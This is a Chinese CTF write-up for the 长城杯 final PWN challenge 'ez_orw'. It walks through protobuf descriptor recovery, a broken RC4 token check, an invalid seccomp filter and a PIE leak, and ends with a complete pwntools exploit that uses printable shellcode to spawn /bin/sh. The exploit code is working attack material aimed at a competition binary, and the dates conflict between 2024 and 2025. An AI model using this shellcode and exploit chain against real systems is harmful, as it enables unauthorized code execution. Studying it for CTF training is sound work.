---
赛事: 长城杯
届次: 第二届（暨第十八届 CISCN 创新实践能力赛）
年份: 2024
阶段: 决赛
题目: ez_orw
方向: PWN
来源: https://rocketmadev.github.io/2025/08/03/ccb.ez_orw、https://xz.aliyun.com/news/92001
抓取时间: 2026-12-13
完整度: 完整
---

# ez_orw · 长城杯 2024 决赛

## 题面

环境部署：`./ez_orw`，含 seccomp 沙箱（本题沙箱实为失效状态，见下）。

## 文件属性

| 属性 | 值 |
|---|---|
| Arch | amd64 |
| RELRO | Full |
| Canary | on |
| NX | on |
| PIE | on |
| strip | yes |

## 关键点一：ELF 内嵌 protobuf 描述符

程序用 `protobuf-c` 收发消息（`read(0, buf, 0x100)` → `sub_218D(0, n0xFF, buf)` 即 `msgiao__unpack`）。但结构体定义不在二进制符号里（strip 掉了），而是把 `.proto` 的 **FileDescriptorProto 序列化字节**直接嵌在 ELF 的一个 section 里。

用 [Rea1Atomic/protobuf-pwn-tool](https://github.com/Rea1Atomic/protobuf-pwn-tool) 一行命令把 elf 里的 proto 描述符导出成 `.proto` 文件：

```bash
python3 analy.py -f ez_orw -o recovered.proto
```

然后 `protoc` 生成 C 头 + Python binding：

```bash
protoc --c_out=. ez_orw.proto
cat << EOF > c.c
#include "ez_orw.pb-c.h"
int main() {}
EOF
gcc -g c.c ez_orw.pb-c.c
protoc --python_out=. ez_orw.proto
```

把编译出的带调试信息的可执行文件拖进 Ghidra，直接能看到结构体成员布局（这就是为什么 `sub_1D96` 里用 `*(_QWORD *)(qword_5058 + 24)` 这种裸偏移取值）。脚本里 `import ez_orw_pb2` 即可用。

还原出的消息结构（成员顺序与偏移对应）：

| 字段 | 偏移 | 说明 |
|---|---|---|
| `giaotoken` | +64 | RC4 密文 token，走 `sub_19A1` 校验 |
| `giaoid` | +24 | 须等于 `1131796` = `0x114514` |
| `giaosize` | +32 | 须等于 `4281361` = `0x415411` |
| `giaocontent` | +48 | shellcode 指针 |
| `giaolen` | +40 | shellcode 长度 |

## 关键点二：坏的 RC4

`sub_19A1` 里对 `giaotoken` 做检查，两个函数一读就知道是 RC4。但按标准 RC4 解密，明文前半段是不可见字符：

```python
from Crypto.Cipher import ARC4
ciphertext = bytes.fromhex('''
6a 36 af a6 7b a8 5f b9  63 7d 83 c7 0c 1c 8d 91
d3 f2 6e 6b b3 f9 77 f8  bf e2 88 e8 fc ec fd 8e
fd 92 fe 40
''')
key = b'114514giaogiaogiao99'
print(ARC4.new(key).decrypt(ciphertext))
```

只解出后半段。因为 RC4 加解密对称，**把 token 直接填成密文，再用 gdb 让程序跑它自己的加密函数，从内存里读明文**：

```gdb
b *sub_19A1+0x??        # 进入校验前
set {char[38]}<addr> = {0x6a,0x36,0xaf,...}
```

正确明文是一个 UUID：`87dd78e1-9025-4d57-9c2e-418608b3bbea`（坑点是实现里 `S` 盒初始化的循环上界写错了，导致只有部分字节被正常流加密）。

## 关键点三：坏掉的 seccomp

`sub_17CC` 装沙箱。要拿 filter 可以 gdb 把 `rip` 直接改到 `prctl` 调用处跳过前置输入，把 filter 导出后用 `seccomp-tools` 解析 —— 结果发现 **goto 跳转的目标行号大于 filter 长度**。这种明显错误内核直接拒绝，`seccomp` 系统调用失败，沙箱等于没装上。

于是可以直接 `execve`。

## 关键点四：可见字符 shellcode

`sub_1908` 检查 `giaocontent` 每个字节必须可打印（不能有 `<= 0x1f` 与 `0x7f`）；`giaolen` 必须小于 `dword_5008`（最大 shellcode 长度）；且 `read` 的总字节数 ≤ 0xff。

拿 PIE 基址：第一次故意让 `giaoid` 校验失败，程序会再读一个整数，若 ≤ `0xff` 就 `printf("%p", &dword_5008)` 泄 PIE。

```python
t.sendlineafter(b'DO U', b'0x0')
t.sendlineafter(b'replenish\n', b'64')
pie_base = int(t.recv(14), 16) - 0x5008
```

可见字符 shellcode 用自写 xor 技巧绕过（把 `syscall` 的 `0f 05` 藏在 `0x2020` 异或里现算）：

```python
code = '''
push rax
pop rbx                 // rbx = shellcode 地址
push 0x20
pop rax
xor al, 0x20
push rax
push rax
push rax
pop rsi
pop rdx                 // rsi = rdx = 0
push 0x20202020
pop rcx
xor word ptr [rbx + 0x20], cx   // 2f2f -> 0f05
xor rax, qword ptr [rbx + 0x22]
push rax
push rsp
pop rdi                 // rdi = "/bin/sh"
push 0x3b
pop rax                 // SYS_execve
'''
shellcode = asm(code) + b'\x2f\x25/bin/sh'
```

（也可直接用 ALPHA3 把任意 shellcode 编码成可见字符，但长度不固定，要按 `dword_5008` 上限压。）

## 完整 exp

```python
from pwn import *
import string
import ez_orw_pb2

context.arch = 'amd64'
EXE = './ez_orw'
printable = bytes(string.printable, 'utf-8')

def payload(lo: int):
    global t
    t = process(EXE) if lo else remote('', 9999)

    t.sendlineafter(b'DO U', b'0x0')
    t.sendlineafter(b'replenish\n', b'64')
    pie_base = int(t.recv(14), 16) - 0x5008
    t.sendline(hex(pie_base + 0x3041).encode())   # "yes" 的地址

    code = '''
    push rax
    pop rbx
    push 0x20
    pop rax
    xor al, 0x20
    push rax
    push rax
    push rax
    pop rsi
    pop rdx
    push 0x20202020
    pop rcx
    xor word ptr [rbx + 0x20], cx
    xor rax, qword ptr [rbx + 0x22]
    push rax
    push rsp
    pop rdi
    push 0x3b
    pop rax
    '''
    shellcode = asm(code) + b'\x2f\x25/bin/sh'
    assert len(shellcode) == 0x20 + 9 and all(b in printable for b in shellcode)

    msg = ez_orw_pb2.Msgiao()
    msg.giaoid = 0x114514
    msg.giaosize = 0x415411
    msg.giaotoken = b'87dd78e1-9025-4d57-9c2e-418608b3bbea'
    msg.giaocontent = shellcode
    t.sendafter(b'your giao', msg.SerializeToString())

    t.interactive()

payload(1)
```

## Flag

`完整度: 完整` —— exp 全链路可复现；作者未贴 flag 字面值，实跑后从 `/flag` 读取。

## 参考

- RocketDev《长城杯 2025 决赛 - orw》 <https://rocketmadev.github.io/2025/08/03/ccb.ez_orw>（2025-08-03，含完整 exp 与 4 个关键点）
- 《2025ciscn 决赛 ez_orw》 <https://xz.aliyun.com/news/92001>（`mmap(v1 % 0x7FFFFFFF, 0x1000, 7, 34, -1, 0)` 的 RWX 页初始化、可见字符检查细节）
- [Rea1Atomic/protobuf-pwn-tool](https://github.com/Rea1Atomic/protobuf-pwn-tool)（提取 ELF 内嵌 proto 描述符）
